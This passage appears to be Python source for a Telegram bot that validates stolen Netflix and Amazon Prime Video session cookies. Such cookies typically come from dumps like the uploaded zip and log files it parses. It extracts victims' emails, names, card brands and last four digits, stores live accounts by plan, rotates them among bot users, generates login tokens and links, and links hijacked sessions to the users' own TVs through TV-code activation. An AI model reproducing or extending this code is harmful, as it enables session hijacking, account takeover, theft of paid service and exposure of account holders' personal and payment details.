                r'"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html
            ))
            if not plan:
                for c in ("Premium", "Standard with ads", "Standard", "Basic", "Mobile"):
                    if c in html:
                        plan = c
                        break
            plan = plan or "Unknown"
            plan_key = normalize_plan(plan)
            price = _djs(_rx(r'"planPrice"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html))
            extra_raw = _rx(r'"extraMemberSlots"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*(\d+)', html, "0")
            extra = int(extra_raw) > 0 if extra_raw.isdigit() else False
            name = _djs(_rx(r'"userInfo"\s*:\s*\{\s*"name"\s*:\s*"([^"]+)"', html)) or _djs(_rx(r'"firstName"\s*:\s*"([^"]+)"', html))

            # payment / billing extras
            _pm = html[html.find('"paymentMethods"'):html.find('"paymentMethods"') + 3500] if '"paymentMethods"' in html else ""
            card_brand = _rx(r'"paymentOptionLogo"\s*:\s*"([^"]+)"', _pm) or _rx(
                r'"type"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', _pm
            )
            pay_type = _rx(r'"paymentMethod"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', _pm)
            card_last4 = _rx(r'"displayText"\s*:\s*"([^"]+)"', _pm) or _rx(
                r'"displayText"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', _pm
            )
            nextbill = _djs(_rx(r'"nextBillingDate"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html))
            streams = _rx(r'"maxStreams"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*(\d+)', html)
            q_raw = _rx(r'"videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html).upper()
            quality_map = {"UHD": "uhd 4k", "FHD": "fhd 1080p", "HD": "hd 720p", "SD": "sd 480p"}
            quality = quality_map.get(q_raw, q_raw.lower() if q_raw else None)

            nid = jar.get("NetflixId") or jar.get("SecureNetflixId")
            result.update({
                "status": "working", "plan": plan, "plan_key": plan_key, "email": email,
                "country": country, "extra_members": extra, "name": name, "price": price,
                "netflix_id": nid, "error": None,
                "card_brand": card_brand or None,
                "pay_type": pay_type or None,
                "card_last4": card_last4 or None,
                "next_billing": nextbill or None,
                "max_streams": streams or None,
                "video_quality": quality,
            })
            if need_token and nid:
                tok = generate_nftoken(nid)
                if tok:
                    links = build_nftoken_links(tok)
                    result["token"] = tok
                    result["login_pc"] = links["pc"]
                    result["login_mobile"] = links["mobile"]
                    result["login_mobile_web"] = links.get("mobile_web") or links["mobile"]
                    result["login_tv"] = links["tv"]
            return result
        except (RequestException, ConnectionError, RemoteDisconnected) as e:
            last_err = str(e)
            time.sleep(0.35 + attempt * 0.3)
        except Exception as e:
            result["error"] = str(e)
            return result
    result["status"] = "error"
    result["error"] = last_err or "max retries"
    return result


def activate_tv_code(cookie_header_or_list, code: str) -> Tuple[bool, str]:
    """Activate Netflix TV code with cookie session. Accepts 4728-4829 style codes."""
    code = re.sub(r"[^A-Za-z0-9]", "", code or "").upper()
    if len(code) < 4 or len(code) > 12:
        return False, "invalid code — send only the tv code like 5483-4792"

    if isinstance(cookie_header_or_list, list):
        jar = cookies_to_dict(cookie_header_or_list)
        cookie_hdr = cookies_to_header(cookie_header_or_list)
    else:
        cookie_hdr = str(cookie_header_or_list)
        jar = {}
        for part in cookie_hdr.split(";"):
            if "=" in part:
                k, _, v = part.partition("=")
                jar[k.strip()] = v.strip()

    if not jar.get("NetflixId") and not jar.get("SecureNetflixId"):
        return False, "cookie missing NetflixId"

    sess = requests.Session()
    sess.verify = False
    sess.trust_env = False
    for k, v in jar.items():
        sess.cookies.set(k, v, domain=".netflix.com", path="/")

    headers = {
        "User-Agent": UA_WEB,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Origin": "https://www.netflix.com",
        "Referer": "https://www.netflix.com/tv2",
    }

    last_err = None
    for attempt in range(3):
        try:
            # warm session
            try:
                sess.get("https://www.netflix.com/", headers=headers, timeout=15, allow_redirects=True)
            except Exception:
                pass

            r = sess.get("https://www.netflix.com/tv2", headers=headers, timeout=25, allow_redirects=True)
            html = r.text or ""
            auth = None
            for pat in [
                r'name="authURL"\s+value="([^"]+)"',
                r'authURL"\s*value="([^"]+)"',
                r'"authURL"\s*:\s*"([^"]+)"',
                r"authURL['\"]?\s*[:=]\s*['\"]([^'\"]+)",
            ]:
                m = re.search(pat, html)
                if m:
                    auth = m.group(1)
                    break
            if not auth:
                r = sess.get("https://www.netflix.com/tv8", headers=headers, timeout=20, allow_redirects=True)
                html = r.text or ""
                for pat in [
                    r'name="authURL"\s+value="([^"]+)"',
                    r'authURL"\s*value="([^"]+)"',
                    r'"authURL"\s*:\s*"([^"]+)"',
                ]:
                    m = re.search(pat, html)
                    if m:
                        auth = m.group(1)
                        break
            if not auth:
                if "login" in (r.url or "").lower():
                    return False, "cookie dead — redirected to login"
                last_err = "could not extract authURL"
                time.sleep(0.8)
                continue

            payload = {
                "flow": "websiteSignUp",
                "authURL": auth,
                "flowMode": "login",
                "withFields": "code",
                "code": code,
                "isTvUrl2": "true",
                "action": "loginAction",
            }
            post_headers = dict(headers)
            post_headers["Content-Type"] = "application/x-www-form-urlencoded"
            post_headers["Referer"] = "https://www.netflix.com/tv2"
            r2 = sess.post(
                "https://www.netflix.com/tv2",
                data=payload,
                headers=post_headers,
                timeout=30,
                allow_redirects=True,
            )
            final = (r2.url or "").lower()
            body = (r2.text or "").lower()
            if any(x in final for x in ("/browse", "/tv/out/success", "/profiles", "success")):
                return True, "tv login done — check your tv"
            if "invalid" in body or "incorrect" in body:
                return False, "code invalid or expired — get a fresh code"
            if "expired" in body and "code" in body:
                return False, "code expired — get a new one on tv"
            if any(x in body for x in ("success", "activated", "signed in", "start watching", "you're in")):
                return True, "tv login done — check your tv"
            # soft success: many regions return 200 with no clear string
            if r2.status_code in (200, 302) and "login" not in final:
                return True, "code submitted — check your tv screen"
            last_err = f"unexpected response ({r2.status_code})"
        except (RequestException, ConnectionError, RemoteDisconnected) as e:
            last_err = str(e)[:120]
            time.sleep(1.0 + attempt)
        except Exception as e:
            last_err = str(e)[:120]
            time.sleep(0.8)
    return False, f"tv error: {last_err or 'failed'}"



# ═══════════════════ STORE ═══════════════════
def store_add_working(results: List[dict]) -> dict:
    """Add working hits to store. Returns counts per plan + total."""
    store = load_store()
    seen = set()
    for plan_list in store.values():
        for e in plan_list:
            if e.get("fp"):
                seen.add(e["fp"])
    counts = {"premium": 0, "standard": 0, "basic": 0, "mobile": 0, "other": 0}
    added = 0
    for h in results:
        if h.get("status") != "working":
            continue
        fp = cookie_fingerprint(h["cookies"])
        if fp and fp in seen:
            continue
        if fp:
            seen.add(fp)
        key = h.get("plan_key") or normalize_plan(h.get("plan", ""))
        if key not in store:
            key = "other"
        entry = {
            "id": fp[:16] if fp else hashlib.md5(str(time.time()).encode()).hexdigest()[:16],
            "fp": fp,
            "plan": key,
            "plan_name": h.get("plan"),
            "email": h.get("email"),
            "country": h.get("country"),
            "extra": h.get("extra_members"),
            "price": h.get("price"),
            "pay_type": h.get("pay_type"),
            "card_brand": h.get("card_brand"),
            "card_last4": h.get("card_last4"),
            "next_billing": h.get("next_billing"),
            "video_quality": h.get("video_quality"),
            "max_streams": h.get("max_streams"),
            "cookie_header": cookies_to_header(h["cookies"]),
            "cookies": h["cookies"],
            "added": datetime.utcnow().isoformat() + "Z",
            "used": 0,
        }
        store[key].append(entry)
        counts[key] = counts.get(key, 0) + 1
        added += 1
    save_store(store)
    counts["total"] = added
    return counts


def store_stats() -> str:
    store = load_store()
    plan_icons = {"premium": "👑", "standard": "⭐", "basic": "📺", "mobile": "📱", "other": "🔹"}
    lines = ["📦 <b>NETFLIX COOKIE STORE</b>\n<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>"]
    total = 0
    for k in ("premium", "standard", "basic", "mobile", "other"):
        n = len(store.get(k, []))
        total += n
        icon = plan_icons.get(k, "🔹")
        lines.append(f"{icon} <b>{k.title()}</b>  ·  <code>{n}</code> cookies")
    lines.append(f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>")
    lines.append(f"💎 <b>Total Stock:</b>  <code>{total}</code>")
    return "\n".join(lines)


def take_from_store(plan_key: str, need_token: bool = True) -> Optional[dict]:
    """Pick least-used live cookie for plan (rotation — different users get different accounts)."""
    store = load_store()
    bucket = list(store.get(plan_key, []))
    if not bucket:
        return None
    # rotate: least used first, then oldest
    bucket.sort(key=lambda e: (int(e.get("used") or 0), e.get("added") or ""))
    dead = []
    winner = None
    for entry in bucket[:15]:
        cookies = entry.get("cookies")
        if not cookies:
            hdr = entry.get("cookie_header", "")
            cookies = parse_cookie_file(hdr.encode(), "store") or []
        res = check_one_cookie(cookies, entry.get("email") or "store", need_token=False)
        if res["status"] != "working":
            dead.append(entry["id"])
            continue
        real = res.get("plan_key") or plan_key
        if real != plan_key and real in store:
            entry2 = dict(entry)
            entry2["plan"] = real
            entry2["plan_name"] = res.get("plan")
            entry2["email"] = res.get("email")
            store[plan_key] = [e for e in store[plan_key] if e.get("id") != entry["id"]]
            store.setdefault(real, []).append(entry2)
            save_store(store)
            continue
        # generate token here with both ids
        if need_token:
            jar = cookies_to_dict(cookies)
            nid = jar.get("NetflixId") or res.get("netflix_id")
            sec = jar.get("SecureNetflixId")
            tok = None
            for _ in range(3):
                tok = generate_nftoken(nid, secure_id=sec, extra_cookies=jar)
                if tok:
                    break
                time.sleep(0.5)
            if tok:
                links = build_nftoken_links(tok)
                res["token"] = tok
                res["login_pc"] = links["pc"]
                res["login_mobile"] = links["mobile"]
                res["login_mobile_web"] = links.get("mobile_web") or links["mobile"]
                res["login_tv"] = links["tv"]
            res["netflix_id"] = nid
        winner = (entry, res)
        break
    if dead:
        store = load_store()
        store[plan_key] = [e for e in store.get(plan_key, []) if e.get("id") not in dead]
        save_store(store)
    if not winner:
        return None
    entry, res = winner
    store = load_store()
    for i, e in enumerate(store.get(plan_key, [])):
        if e.get("id") == entry["id"]:
            store[plan_key][i]["used"] = int(e.get("used") or 0) + 1
            store[plan_key][i]["email"] = res.get("email") or e.get("email")
            break
    save_store(store)
    return {"entry": entry, "check": res}




# ═══════════════════ PRIME VIDEO TV (from primevideo_tv_login) ═══════════════════
AMZ_CBL_URL = "https://www.amazon.com/a/code"
PV_BROWSER_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
)
DEF_HDRS = {
    "User-Agent": PV_BROWSER_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}


def normalize_to_netscape(raw_input: str) -> str:
    if not raw_input:
        return ""
    s = raw_input.strip()
    if s.startswith("[") and s.endswith("]"):
        try:
            arr, lines = json.loads(s), ["# Netscape HTTP Cookie File"]
            for c in arr:
                if not isinstance(c, dict):
                    continue
                dom = c.get("domain", ".amazon.com")
                pfx = "#HttpOnly_" if c.get("httpOnly") and not str(dom).startswith("#HttpOnly_") else ""
                lines.append(
                    f"{pfx}{dom}\tTRUE\t{c.get('path','/')}\t"
                    f"{'TRUE' if c.get('secure') else 'FALSE'}\t"
                    f"{int(c.get('expirationDate', 0) or 0)}\t{c.get('name','')}\t{c.get('value','')}"
                )
            return "\n".join(lines)
        except Exception:
            pass
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=',1)[0].strip()}\t{p.split('=',1)[1].strip()}"
            for p in s.split(";") if "=" in p
        )
    ck_lines = ["# Netscape HTTP Cookie File"]
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck_lines.append(line)
    return "\n".join(ck_lines) if len(ck_lines) > 1 else s


def parse_netscape_cookies(raw_cookie_text: str) -> dict:
    ck = {}
    for line in (raw_cookie_text or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck


def build_amazon_cookie_header(cookies_dict: dict) -> str:
    pairs = []
    for k, v in cookies_dict.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.append(f"{ak}={v}")
        if ak != k:
            pairs.append(f"{k}={v}")
    return "; ".join(pairs)


def build_prime_cookie_header(cookies_dict: dict) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


def _prime_keys_present(text: str) -> bool:
    t = text or ""
    keys = (
        "at-main", "at-main-av", "session-token", "ubid-main", "ubid-main-av",
        "x-main", "sess-at-main", "sst-main",
    )
    return any(k in t for k in keys)


def extract_prime_accounts_from_text(text: str, source_name: str = "HITS") -> list:
    """Accept netscape, header string, JSON list/dict, multi-account dumps."""
    if not text or not text.strip():
        return []
    text = text.strip()
    out = []

    # JSON array of cookies or array of accounts
    if text.startswith("[") or text.startswith("{"):
        try:
            data = json.loads(text)
            if isinstance(data, dict):
                data = [data]
            if isinstance(data, list) and data:
                # list of cookie objects
                if all(isinstance(c, dict) and ("name" in c or "Name" in c) for c in data[:3]):
                    # single account as cookie list
                    lines = ["# Netscape HTTP Cookie File"]
                    for c in data:
                        if not isinstance(c, dict):
                            continue
                        name = c.get("name") or c.get("Name")
                        value = c.get("value") if "value" in c else c.get("Value")
                        if not name:
                            continue
                        dom = c.get("domain") or c.get("Domain") or ".amazon.com"
                        path = c.get("path") or c.get("Path") or "/"
                        secure = "TRUE" if c.get("secure") or c.get("Secure") else "FALSE"
                        exp = int(c.get("expirationDate") or c.get("expires") or 0)
                        lines.append(f"{dom}\tTRUE\t{path}\t{secure}\t{exp}\t{name}\t{value}")
                    blob = "\n".join(lines)
                    if _prime_keys_present(blob):
                        return [{"raw": blob, "label": f"{source_name} json"}]
                # list of {cookie: "..."} / {raw: "..."} / header strings
                for i, item in enumerate(data):
                    if isinstance(item, str) and _prime_keys_present(item):
                        out.append({"raw": normalize_to_netscape(item), "label": f"{source_name} #{i+1}"})
                    elif isinstance(item, dict):
                        raw = item.get("raw") or item.get("cookie") or item.get("cookies") or ""
                        if isinstance(raw, list):
                            raw = json.dumps(raw)
                        if isinstance(raw, str) and _prime_keys_present(raw):
                            out.append({"raw": normalize_to_netscape(raw), "label": item.get("label") or f"{source_name} #{i+1}"})
                        elif any(k in item for k in ("at-main", "at-main-av", "session-token", "ubid-main")):
                            # flat dict of name->value
                            pairs = []
                            for k, v in item.items():
                                if isinstance(v, (str, int, float)):
                                    pairs.append(f"{k}={v}")
                            if pairs:
                                out.append({"raw": normalize_to_netscape("; ".join(pairs)), "label": f"{source_name} #{i+1}"})
                if out:
                    return out
        except Exception:
            pass

    # $ or === separators
    for pat in [r"\r?\n\s*\$\s*(?:\r?\n|$)", r"\r?\n\s*[-=~*]{3,}\s*(?:\r?\n|$)"]:
        if re.search(pat, text):
            raws = [b.strip() for b in re.split(pat, text) if _prime_keys_present(b)]
            if raws:
                return [{"raw": normalize_to_netscape(b), "label": f"{source_name} #{i+1}"} for i, b in enumerate(raws)]

    # multiple netscape headers
    if text.lower().count("netscape") > 1 or text.count("# Netscape") > 1:
        parts = [p.strip() for p in re.split(r"(?=# Netscape HTTP Cookie File)", text, flags=re.I) if p.strip()]
        raws = [p for p in parts if _prime_keys_present(p)]
        if raws:
            return [{"raw": normalize_to_netscape(p), "label": f"{source_name} #{i+1}"} for i, p in enumerate(raws)]

    # split on repeated at-main rows (netscape multi-account)
    lines, blocks, curr, seen = text.splitlines(), [], [], False
    for line in lines:
        if ("\tat-main-av\t" in line or "\tat-main\t" in line or "\tat-main " in line) and seen:
            blocks.append("\n".join(curr).strip())
            curr = [line]
        else:
            if "\tat-main" in line:
                seen = True
            curr.append(line)
    if curr:
        blocks.append("\n".join(curr).strip())
    valid = [b for b in blocks if _prime_keys_present(b)]
    if len(valid) > 1:
        return [{"raw": normalize_to_netscape(b), "label": f"{source_name} #{i+1}"} for i, b in enumerate(valid)]

    # header-style single / multi: at-main=...; session-token=...
    if "at-main=" in text or "session-token=" in text or "ubid-main=" in text:
        # try blank-line split
        chunks = [c.strip() for c in re.split(r"\n\s*\n+", text) if _prime_keys_present(c)]
        if len(chunks) > 1:
            return [{"raw": normalize_to_netscape(c), "label": f"{source_name} #{i+1}"} for i, c in enumerate(chunks)]
        return [{"raw": normalize_to_netscape(text), "label": f"{source_name} single"}]

    if _prime_keys_present(text):
        return [{"raw": normalize_to_netscape(text), "label": f"{source_name} single"}]
    return []



def validate_prime_session(cookies_dict: dict) -> dict:
    if not any(k in cookies_dict for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "expired": True, "error": "missing auth cookies"}
    try:
        r = requests.get(
            AMZ_CBL_URL,
            headers={**DEF_HDRS, "Cookie": build_amazon_cookie_header(cookies_dict)},
            allow_redirects=False,
            timeout=12,
            verify=False,
        )
        if r.status_code == 200 and ("cbl-input-code-form" in r.text or "cbl-registration-field" in r.text):
            return {"valid": True, "expired": False}
        if r.status_code in (301, 302, 307) and "signin" in r.headers.get("Location", ""):
            return {"valid": False, "expired": True, "error": "session expired"}
        return {"valid": False, "expired": False, "error": f"http {r.status_code}"}
    except Exception as e:
        return {"valid": False, "expired": False, "error": str(e)[:120]}


def fetch_prime_subscription(cookies_dict: dict) -> dict:
    lc = cookies_dict.get("lc-main-av") or cookies_dict.get("lc-main") or "en_US"
    info = {
        "valid": False,
        "plan": "Prime Video",
        "country": lc.split("_")[-1].upper() if "_" in lc else "US",
        "account_name": None,
        "payment_method": None,
        "subscription_id": None,
        "profiles": None,
        "ubid": cookies_dict.get("ubid-main-av") or cookies_dict.get("ubid-main") or "Unknown",
        "is_subscribed": False,
    }
    try:
        r = requests.get(
            "https://www.primevideo.com/settings/your-account",
            headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
            allow_redirects=False,
            timeout=12,
            verify=False,
        )
        if r.status_code in (301, 302, 303, 307, 308) and "/region/" in r.headers.get("Location", ""):
            loc = r.headers.get("Location", "")
            url = loc if loc.startswith("http") else f"https://www.primevideo.com{loc}"
            r = requests.get(url, headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)}, allow_redirects=False, timeout=12, verify=False)
        if r.status_code == 200:
            t = r.text
            info["valid"] = True
            c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', t)
            plan_m = re.search(r'"header":\s*\{\s*"title":\s*\{[^}]*"string":\s*"([^"]+)"', t)
            sub_m = re.search(r'subscriptionId=([A-Z0-9]+)', t)
            if c_m:
                info["country"] = c_m.group(1).upper()
            if sub_m:
                info["subscription_id"] = sub_m.group(1)
            info["plan"] = plan_m.group(1) if plan_m else ("Amazon Prime" if "Amazon Prime" in t else "Prime Video")
            card_m = re.search(r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"\s*\}', t)
            hdr_m = re.search(r'"paymentMethodHeader":\s*"([^"]+)"', t)
            if card_m:
                info["payment_method"] = f"{hdr_m.group(1) if hdr_m else 'Card'} •••• {card_m.group(2)}"
            info["is_subscribed"] = bool(info["subscription_id"] or info["payment_method"])
        else:
            info["valid"] = True
    except Exception:
        pass
    return info


def pair_prime_smart_tv(cookies_dict: dict, tv_code: str) -> dict:
    from urllib.parse import urlparse, parse_qs
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6:
        return {"success": False, "error": "invalid tv code — need 6 characters"}
    s = requests.Session()
    s.verify = False
    ck_hdr = build_amazon_cookie_header(cookies_dict)
    hdrs = {**DEF_HDRS, "Cookie": ck_hdr}
    try:
        r = s.get(AMZ_CBL_URL, headers=hdrs, allow_redirects=False, timeout=12)
    except Exception as e:
        return {"success": False, "error": f"cbl unreachable: {e}"}
    if r.status_code in (301, 302) and "signin" in r.headers.get("Location", ""):
        return {"success": False, "error": "session expired"}
    if r.status_code != 200:
        return {"success": False, "error": f"cbl page http {r.status_code}"}
    csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf_m:
        return {"success": False, "error": "csrf token missing"}
    lang_m = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    for k, v in s.cookies.get_dict().items():
        ck_hdr += f"; {k}={v}"
    post_hdrs = {
        **hdrs,
        "Cookie": ck_hdr,
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://www.amazon.com",
        "Referer": AMZ_CBL_URL,
    }
    try:
        pr = s.post(
            AMZ_CBL_URL,
            data={
                "csrfToken": csrf_m.group(1),
                "cbl-code": code,
                "language": lang_m.group(1) if lang_m else "en_US",
            },
            headers=post_hdrs,
            allow_redirects=False,
            timeout=15,
        )
    except Exception as e:
        return {"success": False, "error": f"submit failed: {e}"}
    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}
    if "/a/code/info" in loc:
        try:
            ir = s.get(loc if loc.startswith("http") else f"https://www.amazon.com{loc}", headers=hdrs, timeout=12)
            dev_m = re.search(r'<div class="a-column a-span9 a-span-last">\s*([^<]+)\s*</div>', ir.text, re.I)
            app_csrf = (re.search(r'name=[\'"]csrfToken[\'"]\s+value=[\'"]([^\'"]+)[\'"]', ir.text, re.I) or csrf_m).group(1)
            ar = s.post(
                "https://www.amazon.com/a/code/info/approve",
                data={"cbl-code": code, "csrfToken": app_csrf},
                headers={**post_hdrs, "Referer": loc},
                allow_redirects=False,
                timeout=15,
            )
            aloc = ar.headers.get("Location", "")
            ast = parse_qs(urlparse(aloc).query).get("cbl-status", [""])[0]
            if any(k in aloc or k in ast for k in ("success", "successfully_authorized")) or ar.status_code == 200:
                return {"success": True, "device": dev_m.group(1).strip() if dev_m else "Smart TV"}
            return {"success": False, "error": f"authorization rejected ({ast or aloc})"}
        except Exception as e:
            return {"success": False, "error": f"approve step: {e}"}
    if "invalid_code" in st or "invalid_code" in loc:
        return {"success": False, "error": "tv code invalid or expired"}
    if "/ap/signin" in loc:
        return {"success": False, "error": "session expired"}
    if pr.status_code == 200 and any(k in pr.text for k in ("success", "Connected", "Connecté")):
        return {"success": True, "device": "Smart TV"}
    return {"success": False, "error": "tv authorization unsuccessful"}

# ═══════════════════ UI ═══════════════════


def user_gate(chat_id: int, uid: int, username: str = "", full_name: str = "") -> bool:
    """Track user, check ban + force join (Crunchyroll inline style). Returns True if allowed."""
    track_user(uid, username, full_name)
    banned, why = is_banned(uid)
    if banned:
        send_message(chat_id, f"⛔ <b>You are banned</b>\n<blockquote>{why}</blockquote>")
        return False
    missing = check_force_join(uid)
    if missing:
        send_message(
            chat_id,
            "🔒 <b>Join required channels to use this bot</b>\n"
            "<blockquote>Join all channels below then tap ✅ I Joined</blockquote>",
            reply_markup=join_gate_kb(),
        )
        return False
    return True


def main_menu_kb(uid: int):
    rows = [
        [{"text": "🔎 Check"},      {"text": "🔄 Purify"}],
        [{"text": "🎬 Split"},       {"text": "🎬 TV Login"}],
        [{"text": "📍 Get Basic"},   {"text": "📍 Get Standard"}],
        [{"text": "📍 Get Premium"}, {"text": "📊 My Stats"}],
        [{"text": "⭐ Premium"},     {"text": "··· Help"}],
        [{"text": "💬 Dev"}],
    ]
    if is_admin(uid):
        rows.append([{"text": "🛠 Admin Panel"}])
    return reply_kb(rows)


def admin_menu_kb():
    return reply_kb([
        [{"text": "📤 Upload Netflix"}, {"text": "📊 Netflix Stats"}],
        [{"text": "📤 Upload Prime"}, {"text": "📊 Prime Stats"}],
        [{"text": "📣 Broadcast"}],
        [{"text": "🧹 Clear Netflix"}, {"text": "🧹 Clear Prime"}],
        [{"text": "◀️ Main Menu"}],
    ])


def plan_inline(prefix: str):
    # one button per row = larger on mobile
    return kb([
        [btn("👑  PREMIUM  ·  4K + HDR", f"{prefix}:premium")],
        [btn("⭐  STANDARD  ·  1080p", f"{prefix}:standard")],
        [btn("📺  BASIC  ·  720p", f"{prefix}:basic")],
        [btn("📱  MOBILE  ·  480p", f"{prefix}:mobile")],
        [btn("❌  Cancel", "cancel_action")],
    ])


def format_account_card(res: dict) -> str:
    extra = "✅ Yes" if res.get("extra_members") else "❌ No"
    pay = res.get("pay_type") or res.get("card_brand") or "—"
    if res.get("card_last4"):
        pay = f"{pay} ····{res.get('card_last4')}"
    plan_icons = {"premium": "👑", "standard": "⭐", "basic": "📺", "mobile": "📱"}
    plan_icon = plan_icons.get((res.get("plan") or "").lower(), "🎬")
    lines = [
        "✅ <b>ACCOUNT READY</b>",
        "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>",
        f"📧 <b>Email</b>  <code>{res.get('email') or '—'}</code>",
        f"{plan_icon} <b>Plan</b>  <b>{res.get('plan') or '—'}</b>",
        f"🌍 <b>Country</b>  <code>{res.get('country') or '—'}</code>",
        f"👤 <b>Name</b>  {res.get('name') or '—'}",
        f"💰 <b>Price</b>  {res.get('price') or '—'}",
        f"💳 <b>Payment</b>  {pay}",
        f"🎞 <b>Quality</b>  {res.get('video_quality') or '—'}  ·  🖥 <b>Streams</b> {res.get('max_streams') or '—'}",
        f"📅 <b>Next Bill</b>  {res.get('next_billing') or '—'}",
        f"➕ <b>Extra Members</b>  {extra}",
        "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>",
    ]
    if res.get("login_pc"):
        lines.append("<blockquote>⚡ Tap the buttons below · Mobile link opens in browser · Links expire in ~2 hours</blockquote>")
    return "\n".join(lines)



def progress_bar(done, total, width=12):
    if total <= 0:
        return "░" * width
    filled = min(int(width * done / total), width)
    return "█" * filled + "░" * (width - filled)


def format_progress(done, total, working, expired, errors, current, elapsed):
    bar = progress_bar(done, total)
    pct = int(100 * done / total) if total else 0
    speed = done / elapsed if elapsed > 0.5 else 0
    eta = int((total - done) / speed) if speed > 0 else 0
    speed_str = f"{speed:.1f}/s" if speed > 0 else "—"
    return (
        f"⚡ <b>CHECKING COOKIES</b>\n"
        f"<code>[{bar}] {pct}%</code>\n"
        f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        f"📦 Total: <b>{total}</b>   ✅ Hits: <b>{working}</b>   ❌ Dead: <b>{expired}</b>   ⚠️ Error: <b>{errors}</b>\n"
        f"⏱ Elapsed: <b>{int(elapsed)}s</b>  ·  ETA: <b>{eta}s</b>  ·  Speed: <b>{speed_str}</b>\n"
        f"<blockquote>🔎 {(current or '—')[:60]}</blockquote>"
    )


def load_cookies_from_upload(file_bytes, filename):
    """Load cookie sets. One file can yield many accounts."""
    items = []
    if filename.lower().endswith(".zip"):
        with zipfile.ZipFile(io.BytesIO(file_bytes)) as zf:
            for info in zf.infolist():
                if info.is_dir():
                    continue
                base = os.path.basename(info.filename)
                if not base or base.startswith("."):
                    continue
                low = base.lower()
                if not (low.endswith((".txt", ".json", ".cookies", ".log")) or "cookie" in low):
                    # still try small text files
                    if info.file_size > 2_000_000:
                        continue
                try:
                    raw = zf.read(info)
                    # multi-account split for netscape dumps
                    text_u = raw.decode("utf-8", errors="ignore")
                    if text_u.count("NetflixId") > 1 and "\t" in text_u:
                        blocks = re.split(r"\n\s*\n+", text_u)
                        n = 0
                        for i, block in enumerate(blocks):
                            if "NetflixId" not in block and "SecureNetflixId" not in block:
                                continue
                            cc = netscape_to_list(block) or parse_cookie_file(block.encode(), f"{base}#{i}")
                            if cc:
                                n += 1
                                items.append((f"{base}#{n}", cc))
                        if n:
                            continue
                    c = parse_cookie_file(raw, base)
                    if c:
                        items.append((base, c))
                except Exception:
                    pass
        return items

    text_u = file_bytes.decode("utf-8", errors="ignore")
    # multi NetflixId blocks
    if text_u.count("NetflixId") > 1:
        blocks = re.split(r"\n\s*\n+", text_u)
        for i, block in enumerate(blocks):
            if "NetflixId" not in block and "SecureNetflixId" not in block:
                continue
            cc = netscape_to_list(block) if "\t" in block else parse_cookie_file(block.encode(), f"{filename}#{i}")
            if not cc:
                cc = parse_cookie_file(block.encode(), f"{filename}#{i}")
            if cc:
                items.append((f"{filename}#{i+1}", cc))
        if items:
            return items
    c = parse_cookie_file(file_bytes, filename)
    if c:
        items.append((filename, c))
    return items



# ═══════════════════ HANDLERS ═══════════════════
def nf_status_card(user_id: int) -> str:
    """Build the NF BOT-style status card shown on /start."""
    store = load_store()
    basic_count    = len(store.get("basic", []))
    standard_count = len(store.get("standard", []))
    premium_count  = len(store.get("premium", []))
    prof = get_profile(user_id)
